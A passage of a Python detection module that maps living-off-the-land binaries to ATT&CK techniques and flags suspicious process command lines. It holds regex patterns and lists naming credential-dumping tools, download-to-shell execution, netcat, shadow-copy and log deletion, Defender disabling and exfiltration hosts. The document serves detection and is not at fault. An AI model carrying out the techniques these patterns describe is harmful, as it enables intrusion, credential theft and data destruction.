"""Living-off-the-Land (LotL) telemetry mapper.

Maps legitimate binaries and utilities (PowerShell, WMI, certutil, bitsadmin,
curl, ssh, python, bash, rclone, msbuild, mshta, ...) and flags executions whose
context does not fit the expected pattern for that host/account/binary.

Design rules
------------
* Read-only: nothing here executes, downloads or modifies data.
* No secrets are read, captured or stored. Only command *shape* is examined
  (flags, URLs, paths); any userinfo in a URL is redacted before reporting.
* Every signal is a *hypothesis for investigation*, not a verdict or an
  accusation. Scores and confidence are advisory.
* Baselines are learned from a history window. Without a baseline the tool
  reports what it observed and will not call something "abnormal" purely
  because it is rare.
* Only binaries listed in ``LOTL_BINARIES`` are mapped. Everything else is
  reported as out-of-scope information, not as a finding.
* Signals carry the closest MITRE ATT&CK technique(s) so findings can be
  pivoted into an existing detection/response workflow.

The module is intentionally dependency-free (standard library only) so it can
run on an analyst workstation, in CI, or inside a hardened container.
"""

from __future__ import annotations

import base64
import binascii
import csv
import json
import os
import re
from collections import defaultdict
from dataclasses import dataclass, field
from datetime import datetime, timezone
from typing import Dict, Iterable, List, Optional, Sequence, Tuple

try:
    from defusedxml import ElementTree
except ImportError:  # pragma: no cover - fallback keeps the hardened mitigation
    from xml.etree import ElementTree  # nosec

try:  # package version, for report provenance (never fatal)
    from . import __version__ as TOOL_VERSION
except Exception:  # noqa: BLE001  # pragma: no cover - never fatal
    TOOL_VERSION = "0.0.0"

SCHEMA_VERSION = "1.1"

# Command lines are attacker-controlled text. Analysis is bounded so a crafted
# 10 MB command line cannot turn simple heuristics into a CPU sink; the full
# command is still reported, only the evaluation window is capped.
MAX_ANALYSIS_CHARS = 8192

# ---------------------------------------------------------------------------
# MITRE ATT&CK technique labels (only the ones emitted by this tool)
# ---------------------------------------------------------------------------

ATTACK_TECHNIQUES: Dict[str, str] = {
    "T1003": "OS Credential Dumping",
    "T1003.003": "OS Credential Dumping: NTDS",
    "T1016": "System Network Configuration Discovery",
    "T1021.002": "Remote Services: SMB/Windows Admin Shares",
    "T1033": "System Owner/User Discovery",
    "T1049": "System Network Connections Discovery",
    "T1482": "Domain Trust Discovery",
    "T1573": "Encrypted Channel",
    "T1610": "Deploy Container",
    "T1021.004": "Remote Services: SSH",
    "T1021.006": "Remote Services: WinRM",
    "T1027": "Obfuscated Files or Information",
    "T1036.005": "Masquerading: Match Legitimate Name or Location",
    "T1047": "Windows Management Instrumentation",
    "T1053.005": "Scheduled Task/Job: Scheduled Task",
    "T1057": "Process Discovery",
    "T1059": "Command and Scripting Interpreter",
    "T1059.001": "Command and Scripting Interpreter: PowerShell",
    "T1059.003": "Command and Scripting Interpreter: Windows Command Shell",
    "T1059.004": "Command and Scripting Interpreter: Unix Shell",
    "T1059.005": "Command and Scripting Interpreter: Visual Basic",
    "T1059.006": "Command and Scripting Interpreter: Python",
    "T1059.007": "Command and Scripting Interpreter: JavaScript",
    "T1070.001": "Indicator Removal: Clear Windows Event Logs",
    "T1071": "Application Layer Protocol",
    "T1082": "System Information Discovery",
    "T1087": "Account Discovery",
    "T1105": "Ingress Tool Transfer",
    "T1127.001": "Trusted Developer Utilities Proxy Execution: MSBuild",
    "T1140": "Deobfuscate/Decode Files or Information",
    "T1218": "System Binary Proxy Execution",
    "T1218.004": "System Binary Proxy Execution: InstallUtil",
    "T1218.005": "System Binary Proxy Execution: Mshta",
    "T1218.009": "System Binary Proxy Execution: Regsvcs/Regasm",
    "T1218.010": "System Binary Proxy Execution: Regsvr32",
    "T1218.011": "System Binary Proxy Execution: Rundll32",
    "T1220": "XSL Script Processing",
    "T1490": "Inhibit System Recovery",
    "T1543.003": "Create or Modify System Process: Windows Service",
    "T1547.001": "Boot or Logon Autostart: Registry Run Keys",
    "T1555": "Credentials from Password Stores",
    "T1560.001": "Archive Collected Data: Archive via Utility",
    "T1562.001": "Impair Defenses: Disable or Modify Tools",
    "T1562.004": "Impair Defenses: Disable or Modify System Firewall",
    "T1567.002": "Exfiltration Over Web Service: Exfiltration to Cloud Storage",
    "T1204": "User Execution",
    "T1090": "Proxy",
}

# ---------------------------------------------------------------------------
# Binary catalog
# ---------------------------------------------------------------------------

# kind: what the binary is; shell: whether it is an interpreter/shell.
# techniques: closest ATT&CK technique id(s) for the binary's abuse.
LOTL_BINARIES: Dict[str, dict] = {
    # Scripting / shells
    "powershell": {
        "kind": "scripting",
        "shell": True,
        "role": "script execution",
        "techniques": ["T1059.001"],
    },
    "pwsh": {
        "kind": "scripting",
        "shell": True,
        "role": "script execution",
        "techniques": ["T1059.001"],
    },
    "cmd": {
        "kind": "shell",
        "shell": True,
        "role": "command interpreter",
        "techniques": ["T1059.003"],
    },
    "bash": {"kind": "shell", "shell": True, "role": "shell", "techniques": ["T1059.004"]},
    "sh": {"kind": "shell", "shell": True, "role": "shell", "techniques": ["T1059.004"]},
    "zsh": {"kind": "shell", "shell": True, "role": "shell", "techniques": ["T1059.004"]},
    "ksh": {"kind": "shell", "shell": True, "role": "shell", "techniques": ["T1059.004"]},
    "wscript": {
        "kind": "scripting",
        "shell": False,
        "role": "VBScript host",
        "techniques": ["T1059.005"],
    },
    "cscript": {
        "kind": "scripting",
        "shell": False,
        "role": "VBScript host",
        "techniques": ["T1059.005"],
    },
    "mshta": {
        "kind": "scripting",
        "shell": False,
        "role": "HTML application host",
        "techniques": ["T1218.005"],
    },
    "wmic": {"kind": "management", "shell": False, "role": "WMI wrapper", "techniques": ["T1047"]},
    "wmi": {"kind": "management", "shell": False, "role": "WMI", "techniques": ["T1047"]},
    "rundll32": {
        "kind": "loader",
        "shell": False,
        "role": "DLL export loader",
        "techniques": ["T1218.011"],
    },
    "regsvr32": {
        "kind": "loader",
        "shell": False,
        "role": "COM registration / scrobj.dll",
        "techniques": ["T1218.010"],
    },
    # Developer / build utilities abused for proxy execution
    "msbuild": {
        "kind": "loader",
        "shell": False,
        "role": "build engine (proxy execution)",
        "techniques": ["T1127.001"],
    },
    "installutil": {
        "kind": "loader",
        "shell": False,
        "role": ".NET installer (proxy execution)",
        "techniques": ["T1218.004"],
    },
    "regasm": {
        "kind": "loader",
        "shell": False,
        "role": "assembly registration (proxy execution)",
        "techniques": ["T1218.009"],
    },
    "regsvcs": {
        "kind": "loader",
        "shell": False,
        "role": "assembly services (proxy execution)",
        "techniques": ["T1218.009"],
    },
    "msxsl": {
        "kind": "loader",
        "shell": False,
        "role": "XSL transform host",
        "techniques": ["T1220"],
    },
    "msiexec": {
        "kind": "loader",
        "shell": False,
        "role": "MSI package installer",
        "techniques": ["T1218"],
    },
    "forfiles": {
        "kind": "loader",
        "shell": False,
        "role": "file iteration / child spawn",
        "techniques": ["T1218"],
    },
    "pcalua": {
        "kind": "loader",
        "shell": False,
        "role": "program compatibility assistant",
        "techniques": ["T1218"],
    },
    "msdt": {
        "kind": "loader",
        "shell": False,
        "role": "diagnostics host (Follina-style)",
        "techniques": ["T1218"],
    },
    "odbcconf": {
        "kind": "loader",
        "shell": False,
        "role": "ODBC configuration driver load",
        "techniques": ["T1218"],
    },
    "hh": {"kind": "loader", "shell": False, "role": "compiled help host", "techniques": ["T1218"]},
    # Scheduling / services / registry
    "schtasks": {
        "kind": "scheduling",
        "shell": False,
        "role": "task scheduler",
        "techniques": ["T1053.005"],
    },
    "sc": {
        "kind": "services",
        "shell": False,
        "role": "service control",
        "techniques": ["T1543.003"],
    },
    "reg": {
        "kind": "registry",
        "shell": False,
        "role": "registry access",
        "techniques": ["T1547.001"],
    },
    "at": {
        "kind": "scheduling",
        "shell": False,
        "role": "legacy job scheduler",
        "techniques": ["T1053.005"],
    },
    # Utilities
    "certutil": {
        "kind": "utility",
        "shell": False,
        "role": "certificate/utility",
        "techniques": ["T1105", "T1140"],
    },
    "bitsadmin": {
        "kind": "utility",
        "shell": False,
        "role": "BITS transfer",
        "techniques": ["T1105"],
    },
    "expand": {
        "kind": "archive",
        "shell": False,
        "role": "archive handling",
        "techniques": ["T1560.001"],
    },
    "makecab": {
        "kind": "archive",
        "shell": False,
        "role": "archive handling",
        "techniques": ["T1560.001"],
    },
    "tar": {
        "kind": "archive",
        "shell": False,
        "role": "archive handling",
        "techniques": ["T1560.001"],
    },
    "expand-archive": {
        "kind": "archive",
        "shell": True,
        "role": "archive handling (PowerShell)",
        "techniques": ["T1560.001"],
    },
    "esentutl": {
        "kind": "utility",
        "shell": False,
        "role": "database/file copy util",
        "techniques": ["T1003"],
    },
    "vssadmin": {
        "kind": "discovery",
        "shell": False,
        "role": "shadow copy / backup access",
        "techniques": ["T1490"],
    },
    "wbadmin": {
        "kind": "discovery",
        "shell": False,
        "role": "backup administration",
        "techniques": ["T1490"],
    },
    "fsutil": {
        "kind": "discovery",
        "shell": False,
        "role": "filesystem utilities",
        "techniques": ["T1082"],
    },
    "wevtutil": {
        "kind": "evasion",
        "shell": False,
        "role": "event log utility",
        "techniques": ["T1070.001"],
    },
    "bcdedit": {
        "kind": "evasion",
        "shell": False,
        "role": "boot configuration",
        "techniques": ["T1490"],
    },
    "cmdkey": {
        "kind": "discovery",
        "shell": False,
        "role": "stored credential access",
        "techniques": ["T1555"],
    },
    # Discovery
    "whoami": {
        "kind": "discovery",
        "shell": False,
        "role": "identity discovery",
        "techniques": ["T1033"],
    },
    "ipconfig": {
        "kind": "discovery",
        "shell": False,
        "role": "network discovery",
        "techniques": ["T1016"],
    },
    "nslookup": {
        "kind": "discovery",
        "shell": False,
        "role": "DNS discovery",
        "techniques": ["T1016"],
    },
    "nltest": {
        "kind": "discovery",
        "shell": False,
        "role": "domain discovery",
        "techniques": ["T1482"],
    },
    "ntdsutil": {
        "kind": "discovery",
        "shell": False,
        "role": "directory service utilities",
        "techniques": ["T1003.003"],
    },
    "systeminfo": {
        "kind": "discovery",
        "shell": False,
        "role": "system discovery",
        "techniques": ["T1082"],
    },
    "tasklist": {
        "kind": "discovery",
        "shell": False,
        "role": "process discovery",
        "techniques": ["T1057"],
    },
    "taskkill": {
        "kind": "discovery",
        "shell": False,
        "role": "process termination",
        "techniques": ["T1057"],
    },
    "netstat": {
        "kind": "discovery",
        "shell": False,
        "role": "connection discovery",
        "techniques": ["T1049"],
    },
    "arp": {
        "kind": "discovery",
        "shell": False,
        "role": "ARP table discovery",
        "techniques": ["T1016"],
    },
    "route": {
        "kind": "discovery",
        "shell": False,
        "role": "route discovery",
        "techniques": ["T1016"],
    },
    "netsh": {
        "kind": "evasion",
        "shell": False,
        "role": "network/firewall config",
        "techniques": ["T1562.004"],
    },
    "dnscmd": {
        "kind": "discovery",
        "shell": False,
        "role": "DNS server administration",
        "techniques": ["T1016"],
    },
    # Network / remote
    "curl": {"kind": "network", "shell": False, "role": "HTTP client", "techniques": ["T1105"]},
    "wget": {"kind": "network", "shell": False, "role": "HTTP client", "techniques": ["T1105"]},
    "invoke-webrequest": {
        "kind": "network",
        "shell": True,
        "role": "HTTP client (PowerShell)",
        "techniques": ["T1105"],
    },
    "invoke-restmethod": {
        "kind": "network",
        "shell": True,
        "role": "HTTP client (PowerShell)",
        "techniques": ["T1105"],
    },
    "net": {
        "kind": "network",
        "shell": False,
        "role": "network/share utilities",
        "techniques": ["T1087"],
    },
    "ssh": {
        "kind": "network",
        "shell": False,
        "role": "remote access",
        "techniques": ["T1021.004"],
    },
    "scp": {"kind": "network", "shell": False, "role": "remote copy", "techniques": ["T1021.004"]},
    "sftp": {
        "kind": "network",
        "shell": False,
        "role": "remote file transfer",
        "techniques": ["T1021.004"],
    },
    "rclone": {
        "kind": "network",
        "shell": False,
        "role": "cloud/data sync",
        "techniques": ["T1567.002"],
    },
    "robocopy": {"kind": "network", "shell": False, "role": "file copy", "techniques": ["T1105"]},
    "xcopy": {"kind": "network", "shell": False, "role": "file copy", "techniques": ["T1105"]},
    "azcopy": {
        "kind": "network",
        "shell": False,
        "role": "cloud storage copy",
        "techniques": ["T1567.002"],
    },
    "aws": {"kind": "network", "shell": False, "role": "cloud CLI", "techniques": ["T1567.002"]},
    "plink": {
        "kind": "network",
        "shell": False,
        "role": "SSH client (PuTTY)",
        "techniques": ["T1021.004"],
    },
    "ncat": {"kind": "network", "shell": False, "role": "netcat variant", "techniques": ["T1059"]},
    "nc": {"kind": "network", "shell": False, "role": "netcat", "techniques": ["T1059"]},
    "openssl": {
        "kind": "network",
        "shell": False,
        "role": "TLS/crypto utility",
        "techniques": ["T1573"],
    },
    "ftp": {"kind": "network", "shell": False, "role": "FTP client", "techniques": ["T1071"]},
    "tftp": {"kind": "network", "shell": False, "role": "TFTP client", "techniques": ["T1105"]},
    "winrm": {
        "kind": "network",
        "shell": False,
        "role": "WinRM service",
        "techniques": ["T1021.006"],
    },
    "winrs": {
        "kind": "network",
        "shell": False,
        "role": "WinRM shell",
        "techniques": ["T1021.006"],
    },
    "psexec": {
        "kind": "network",
        "shell": False,
        "role": "remote execution (PsExec)",
        "techniques": ["T1021.002"],
    },
    "wsl": {
        "kind": "shell",
        "shell": True,
        "role": "Windows Subsystem for Linux",
        "techniques": ["T1059.004"],
    },
    # Interpreters
    "python": {
        "kind": "interpreter",
        "shell": False,
        "role": "interpreter",
        "techniques": ["T1059.006"],
    },
    "python3": {
        "kind": "interpreter",
        "shell": False,
        "role": "interpreter",
        "techniques": ["T1059.006"],
    },
    "py": {
        "kind": "interpreter",
        "shell": False,
        "role": "interpreter launcher",
        "techniques": ["T1059.006"],
    },
    "perl": {"kind": "interpreter", "shell": False, "role": "interpreter", "techniques": ["T1059"]},
    "ruby": {"kind": "interpreter", "shell": False, "role": "interpreter", "techniques": ["T1059"]},
    "php": {"kind": "interpreter", "shell": False, "role": "interpreter", "techniques": ["T1059"]},
    "node": {"kind": "interpreter", "shell": False, "role": "runtime", "techniques": ["T1059.007"]},
    "java": {
        "kind": "interpreter",
        "shell": False,
        "role": "JVM launcher",
        "techniques": ["T1059"],
    },
    "docker": {
        "kind": "interpreter",
        "shell": False,
        "role": "container runtime",
        "techniques": ["T1610"],
    },
    "kubectl": {
        "kind": "interpreter",
        "shell": False,
        "role": "Kubernetes CLI",
        "techniques": ["T1610"],
    },
}

# Applications/browsers whose spawning of a LotL binary is the classic
# "unexpected parent" pattern (office, PDF viewers, browsers, remote access).
UNEXPECTED_PARENTS = {
    "winword.exe": "office application",
    "excel.exe": "office application",
    "powerpnt.exe": "office application",
    "outlook.exe": "office application",
    "msaccess.exe": "office application",
    "onenote.exe": "office application",
    "visio.exe": "office application",
    "acrord32.exe": "PDF viewer",
    "acrobat.exe": "PDF viewer",
    "chrome.exe": "browser",
    "msedge.exe": "browser",
    "firefox.exe": "browser",
    "teams.exe": "collaboration client",
    "teamviewer.exe": "remote access tool",
    "winrar.exe": "archive tool",
    "7zfm.exe": "archive tool",
}

# LotL binaries whose appearance as a child of an application is worth flagging.
CHILD_OF_APP = {
    "powershell",
    "pwsh",
    "cmd",
    "wscript",
    "cscript",
    "mshta",
    "rundll32",
    "regsvr32",
    "certutil",
    "bitsadmin",
    "curl",
    "wget",
    "python",
    "python3",
    "rclone",
    "bash",
    "sh",
    "node",
    "java",
    "msbuild",
    "installutil",
}

# Paths commonly used to stage/download tooling (user-writable).
STAGING_HINTS = (
    "\\temp\\",
    "\\windows\\temp\\",
    "/tmp/",  # nosec B108
    "/var/tmp/",  # nosec B108
    "/dev/shm/",  # nosec B108
    "appdata\\local\\temp",
    "appdata/roaming",
    "\\downloads\\",
    "\\users\\public\\",
    "/users/public/",
    "/private/tmp/",
)

# Credential / token / data-theft intent hints found in argument text.
CREDENTIAL_PATTERNS = (
    (
        re.compile(r"mimikatz|lsadump|samdump|secretsdump|crackmapexec|impacket", re.IGNORECASE),
        "credential-dumping tool",
    ),
    (
        re.compile(r"net\s+(?:1)?\s+user\b.*\/domain", re.IGNORECASE),
        "directory account enumeration",
    ),
    (
        re.compile(r"Get-Credential|ConvertTo-SecureString|GetNetworkCredential", re.IGNORECASE),
        "credential object handling",
    ),
    (re.compile(r"cmdkey\b|/pass(?:word)?\s+\S+", re.IGNORECASE), "credential on command line"),
    (
        re.compile(r"\$env:(?:USERPROFILE|APPDATA|PROGRAMDATA|USERNAME)", re.IGNORECASE),
        "environment/path harvesting",
    ),
    (re.compile(r"Invoke-Expression|iex\s+.*\$", re.IGNORECASE), "dynamic code execution"),
)

# Encoding / obfuscation indicators. Each is a hypothesis, not proof.
ENCODING_PATTERNS = (
    (re.compile(r"-enc(odedcommand)?\b", re.IGNORECASE), "-EncodedCommand"),
    (re.compile(r"-nop(?:rogram)?(?:\s|$)", re.IGNORECASE), "-NoProfile"),
    (re.compile(r"-w(?:indowstyle)?\s+(?:hidden|640)\b", re.IGNORECASE), "hidden window"),
    (re.compile(r"frombase64string|convert\.frombase64", re.IGNORECASE), "FromBase64String"),
    (
        re.compile(
            r"download(string|data|file)|invoke-webrequest|invoke-restmethod", re.IGNORECASE
        ),
        "download cmdlet",
    ),
    (re.compile(r"add-type\b|,class\b", re.IGNORECASE), "inline .NET / Add-Type"),
)

# Flags/options that transfer or fetch data.
DOWNLOAD_FLAG_RE = re.compile(
    r"--(?:output|output-document|upload-file|upload|post)\b|-outfile\b|-dest(?:ination)?\b"
    r"|-urlcache\b|-split\b|\bcopy\s+https?://|\bcertutil\b.*-f\b|\bbitsadmin\b.*/transfer\b",
    re.IGNORECASE,
)

# Proxy execution: a trusted binary asked to load a script/URL.
_PROXY_BINS = {
    "rundll32",
    "regsvr32",
    "mshta",
    "msbuild",
    "installutil",
    "regasm",
    "regsvcs",
    "msxsl",
    "msiexec",
    "forfiles",
    "pcalua",
    "msdt",
    "odbcconf",
    "hh",
    "syncappvpublishingserver",
    "scriptrunner",
    "runscripthelper",
}
_PROXY_MARKERS = re.compile(
    r"https?://|javascript:|vbscript:|scrobj\.dll|/i:|\bregsvcs?\b.*\.dll|\.sct\b"
    r"|/logfile=|\bsetup\.dll\b|\.hta\b|\b/comsvcs\b|\.xml\b|\.xsl\b|/u\b",
    re.IGNORECASE,
)

# Defense-evasion / anti-forensics, and destructive recovery inhibition.
DEFENSE_EVASION_PATTERNS = (
    (re.compile(r"\bwevtutil\b[^\n]*\bcl\b", re.IGNORECASE), "clear event logs"),
    (
        re.compile(r"\bvssadmin\b[^\n]*\bdelete\b[^\n]*shadows", re.IGNORECASE),
        "delete shadow copies",
    ),
    (re.compile(r"\bwbadmin\b[^\n]*\bdelete\b", re.IGNORECASE), "delete backups"),
    (
        re.compile(
            r"\bbcdedit\b[^\n]*(?:recoveryenabled\s+no|bootstatuspolicy\s+ignoreallfailures)",
            re.IGNORECASE,
        ),
        "disable recovery/boot policy",
    ),
    (
        re.compile(r"\bnetsh\b[^\n]*advfirewall\b[^\n]*(?:set|reset)", re.IGNORECASE),
        "firewall tampering",
    ),
    (re.compile(r"\bSet-MpPreference\b[^\n]*-Disable", re.IGNORECASE), "disable Defender"),
    (
        re.compile(r"-executionpolicy\s+bypass|Set-ExecutionPolicy\s+bypass", re.IGNORECASE),
        "execution policy bypass",
    ),
    (re.compile(r"\bcipher\b[^\n]*/w", re.IGNORECASE), "wipe free space"),
)

# Persistence primitives.
PERSISTENCE_PATTERNS = (
    (re.compile(r"\bschtasks(?:\.exe)?\b[^\n]*/create", re.IGNORECASE), "scheduled task creation"),
    (
        re.compile(r"\bsc(?:\.exe)?\b\s+(?:create|config)\b", re.IGNORECASE),
        "service creation/config",
    ),
    (re.compile(r"\breg(?:\.exe)?\b\s+add\b[^\n]*\\run\\", re.IGNORECASE), "Run key persistence"),
    (
        re.compile(r"\b(?:Register|New)-ScheduledTask\b", re.IGNORECASE),
        "scheduled task (PowerShell)",
    ),
    (re.compile(r"\bat\s+\d{1,2}:\d{2}", re.IGNORECASE), "at job"),
    (re.compile(r"\bwmic\b[^\n]*\bcall\s+create\b", re.IGNORECASE), "WMI process create"),
)

# Data staging / collection archives.
ARCHIVE_PATTERNS = (
    (
        re.compile(r"\brar(?:\.exe)?\b[^\n]*\ba\b[^\n]*-p", re.IGNORECASE),
        "password-protected archive (rar)",
    ),
    (
        re.compile(r"\b7z(?:a)?(?:\.exe)?\b[^\n]*\ba\b[^\n]*-p", re.IGNORECASE),
        "password-protected archive (7z)",
    ),
    (re.compile(r"\btar\b[^\n]*\b(?:czf|cf|cjf)\b", re.IGNORECASE), "tar archive creation"),
    (re.compile(r"\bmakecab\b", re.IGNORECASE), "cab archive creation"),
)

# Inline interpreter code (hard to audit, common in droppers).
INLINE_PATTERNS = (
    (re.compile(r"\bpython[0-9.]*(?:\.exe)?\s+-c\b", re.IGNORECASE), "python inline code"),
    (re.compile(r"\bperl(?:\.exe)?\s+-e\b", re.IGNORECASE), "perl inline code"),
    (re.compile(r"\bruby(?:\.exe)?\s+-e\b", re.IGNORECASE), "ruby inline code"),
    (re.compile(r"\bnode(?:\.exe)?\s+-e\b", re.IGNORECASE), "node inline code"),
    (re.compile(r"\bphp(?:\.exe)?\s+-r\b", re.IGNORECASE), "php inline code"),
)

# Download-then-execute in a single command line.
DOWNLOAD_EXECUTE_PATTERNS = (
    (
        re.compile(
            r"(?:iwr|invoke-webrequest|invoke-restmethod|downloadstring|downloaddata|downloadfile)\b[^\n]*\|\s*(?:iex|invoke-expression)",
            re.IGNORECASE,
        ),
        "download piped to execution (PowerShell)",
    ),
    (
        re.compile(r"(?:curl|wget)\b[^\n]*\|\s*(?:ba|z|k)?sh\b", re.IGNORECASE),
        "download piped to shell",
    ),
    (re.compile(r"downloadstring\([^)\n]*\)\.invoke\(\)", re.IGNORECASE), "download-and-invoke"),
    (
        re.compile(r"certutil\b[^\n]*https?://[^\n]*(?:&&|&|\|)\s*\S+", re.IGNORECASE),
        "certutil download then execute",
    ),
    (re.compile(r"\bmshta\b[^\n]*https?://", re.IGNORECASE), "mshta remote payload"),
)

URL_RE = re.compile(r"https?://[^\s\"'<>]+", re.IGNORECASE)
URL_USERINFO_RE = re.compile(
    r"(?P<scheme>[a-z]+://)(?P<user>[^\/@:]+):(?P<pw>[^\/@]+)@", re.IGNORECASE
)

# Destination reputation hints (weak signals; never a block).
_FILE_SHARE_HOSTS = (
    "mega.nz",
    "mega.co.nz",
    "pastebin.com",
    "transfer.sh",
    "file.io",
    "anonfiles.com",
    "gofile.io",
    "temp.sh",
    "0x0.st",
    "sendspace.com",
    "uploadfiles.io",
    "bashupload.com",
    "termbin.com",
    "ngrok.io",
    "ngrok-free.app",
    "trycloudflare.com",
    "serveo.net",
    "localtunnel.me",
    "webhook.site",
    "requestbin",
    "pipedream.net",
    "t.me",
    "telegram",
    "discord.com/api/webhooks",
    "dropbox.com",
    "drive.google.com",
    "onedrive.live.com",
)
_IPV4_RE = re.compile(r"^\d{1,3}(?:\.\d{1,3}){3}$")
_URL_HOST_RE = re.compile(r"https?://([^\/\s]+)", re.IGNORECASE)
_URL_PORT_RE = re.compile(r"https?://[^\/\s:]+:(\d+)", re.IGNORECASE)

# Directories a legitimate Windows system binary is expected to live in.
_SYSTEM_DIRS = (
    "c:\\windows\\system32",
    "c:\\windows\\syswow64",
    "c:\\windows\\winsxs",
    "c:\\windows\\",
    "c:\\program files\\powershell",
    "c:\\program files\\windowsapps",
)
# System binaries commonly masqueraded outside their real location.
_SYSTEM_LIKE = {
    "powershell",
    "pwsh",
    "cmd",
    "certutil",
    "rundll32",
    "regsvr32",
    "mshta",
    "schtasks",
    "sc",
    "net",
    "whoami",
    "ipconfig",
    "nslookup",
    "wscript",
    "cscript",
    "wmic",
    "bitsadmin",
    "vssadmin",
    "wevtutil",
    "reg",
    "tasklist",
    "taskkill",
    "systeminfo",
    "netstat",
    "arp",
    "route",
    "at",
    "esentutl",
    "ntdsutil",
    "bcdedit",
    "cmdkey",
    "forfiles",
    "msiexec",
    "msbuild",
    "installutil",
}

_SEP = re.compile(r"[\\/]+")


def _basename(path: str) -> str:
    """Basename of a Windows or POSIX path, tolerating duplicate separators."""
    return _SEP.split(path.strip())[-1] if path.strip() else ""


def mask_url(url: str) -> str:
    """Display-safe URL: embedded user:password is removed."""
    return URL_USERINFO_RE.sub(lambda m: f"{m.group('scheme')}<redacted>@", url)


# Credential-bearing command-line arguments are replaced before a line is
# copied into a report (JSON, console, CSV, HTML, SARIF, Markdown). Only the
# obvious shapes are rewritten: URL userinfo, authorization headers, any flag,
# environment assignment or payload key whose name looks like a password,
# secret, token or key, and values assigned to variables that are later used
# as credentials (indirection).
_SECRET_NAME = (
    r"(?:password|passwd|pwd|secret|token|api[-_]?key|apikey|access[-_]?key|"  # nosec B105
    r"credential|client[-_]?secret|authorization)"
)
# A credential value: a double- or single-quoted string (escaped or not, spaces
# included) or a bare token. Every pass below shares it, so all shapes treat
# quoting the same way.
# The quoted arms close at the first matching quote (lazy body), otherwise an
# escaped closing quote is swallowed as content and two arguments merge into
# one value, which lets the second secret escape. A value whose quote never
# closes falls back to the rest of the token.
_SECRET_VALUE = (
    r"""(?:\\?"(?:[^"\\]|\\.)*?\\?"|\\?"[^\s"'&|();<>]*|"""  # nosec B105
    r"""\\?'(?:[^'\\]|\\.)*?\\?'|\\?'[^\s"'&|();<>]*|[^\s"'&|();<>]+)"""
)
# A credential is a name, a separator and a value, in the three shapes one pass
# rewrites: flags (``--token=x``, ``-Token:x``, ``--password x``), environment
# assignments (``API_KEY=x``) and JSON payload keys (``"password":"x"`` and the
# escaped ``\"password\":\"x\"`` form). Each alternative carries its own separator
# so the prefix survives verbatim; only the value is replaced.
_SECRET_ASSIGNMENT_RE = re.compile(
    rf"(?i)(?:"
    rf"(?P<flag>--?[A-Za-z0-9_-]*{_SECRET_NAME}[A-Za-z0-9_-]*(?:[=:]\s*|\s+))"
    rf"|(?P<env>\b[A-Z0-9_]*{_SECRET_NAME}[A-Z0-9_]*=[ \t]*)"
    rf"|(?P<json_key>\\?[\"']{_SECRET_NAME}\\?[\"'][ \t]*:[ \t]*)"
    rf"|(?:\$[A-Za-z_][A-Za-z0-9_]*[ \t]*=[ \t]*)"
    rf"|(?:\b(?:set|export)[ \t]+[A-Za-z_][A-Za-z0-9_]*[ \t]*=[ \t]*)"
    rf")(?P<value>{_SECRET_VALUE})"
)
# An authorization header carries a scheme plus token, so it is matched first
# and keeps the scheme: the generic pass above would see only ``Bearer`` as the
# value and leave the token behind.
_AUTH_SCHEME = r"(?:bearer|basic|digest|negotiate)"
_AUTH_HEADER_RE = re.compile(
    rf"(?i)(?P<prefix>(?<![A-Za-z0-9])(?:proxy[-_]?)?authorization[ \t]*[:=][ \t]*"
    rf"(?:{_AUTH_SCHEME}\s+)?)(?P<value>{_SECRET_VALUE})"
)


def _redact_match(match: re.Match) -> str:
    """Keep everything the pattern matched before the value, redact the value."""
    value = match.group("value")
    return f"{match.group(0)[: -len(value)]}<redacted>"


def redact_command_line(text: str) -> str:
    """Redact credentials from a command line before it is reported.

    Command lines are attacker-controlled and often carry passwords, API keys
    or tokens as flag values (``--password x``, ``--token=x``, ``-Password:x``)
    or environment assignments (``API_KEY=x``). Only those values are replaced;
    flags, paths and the rest of the command shape stay visible because
    analysts need them. Quoted values are swallowed whole, so a secret with
    spaces (``--password="hunter two"``) is redacted too, as is a whole
    ``Authorization: Bearer <token>`` value and a JSON-style payload entry
    (``"password": "hunter two"``).
    """
    if not text:
        return ""
    redacted = URL_RE.sub(lambda m: mask_url(m.group(0)), text)
    redacted = _AUTH_HEADER_RE.sub(_redact_match, redacted)
    redacted = _SECRET_ASSIGNMENT_RE.sub(_redact_match, redacted)
    return redacted


def _destination_flags(url: str) -> List[str]:
    """Weak reputation hints derived from a URL (never a block decision)."""
    flags: List[str] = []
    m = _URL_HOST_RE.match(url)
    if not m:
        return flags
    host = m.group(1).lower()
    host_no_port = host.split(":")[0]
    if _IPV4_RE.match(host_no_port):
        flags.append("raw IP address")
    if any(h in host for h in _FILE_SHARE_HOSTS):
        flags.append("file-sharing/tunnel host")
    if host_no_port.endswith(".onion"):
        flags.append("Tor hidden service")
    pm = _URL_PORT_RE.match(url)
    if pm and pm.group(1) not in ("80", "443"):
        flags.append(f"non-standard port {pm.group(1)}")
    return flags


# ---------------------------------------------------------------------------
# Offline decoding (preview only - never executed, never written to disk)
# ---------------------------------------------------------------------------

_BASE64_BLOB_RE = re.compile(r"[A-Za-z0-9+/]{16,}={0,2}")


def decode_preview(text: str, limit: int = 200) -> str:
    """Best-effort preview of base64-looking blobs in an argument string.

    This is a *reading* aid for analysts: the decoded bytes are never executed,
    never written to disk, and are truncated and stripped of control characters
    so they cannot corrupt a terminal or a report.
    """
    for blob in _BASE64_BLOB_RE.findall((text or "")[:MAX_ANALYSIS_CHARS]):
        try:
            raw = base64.b64decode(blob + "=" * (-len(blob) % 4), validate=True)
        except (binascii.Error, ValueError):
            continue
        if b"\x00" in raw:
            decoded = raw.decode("utf-16-le", errors="ignore")
        else:
            decoded = raw.decode("utf-8", errors="ignore")
        decoded = "".join(ch for ch in decoded if ch.isprintable())
        decoded = " ".join(decoded.split())
        if len(decoded) >= 8:
            return decoded[:limit]
    return ""


# ---------------------------------------------------------------------------
# Telemetry record
# ---------------------------------------------------------------------------


@dataclass
class ProcessEvent:
    """One process-execution telemetry row.

    Fields are optional and intentionally overlap common Sysmon / EDR schema
    names so exports can be loaded by column name.
    """

    timestamp: str = ""
    host: str = ""
    account: str = ""
    image: str = ""  # executable path (full or basename)
    parent_image: str = ""  # parent executable path
    command_line: str = ""  # arguments / command line if the source records them
    destination: str = ""  # explicit outbound target if the source records it
    event_id: str = ""
    source: str = ""

    @property
    def executable(self) -> str:
        return os.path.basename(self.image.replace("\\", "/")).lower()

    @property
    def parent_executable(self) -> str:
        return os.path.basename(self.parent_image.replace("\\", "/")).lower()

    @property
    def cmdline(self) -> str:
        return self.command_line or ""

    @property
    def destination_url(self) -> str:
        if self.destination:
            return mask_url(self.destination)
        urls = URL_RE.findall(self.cmdline)
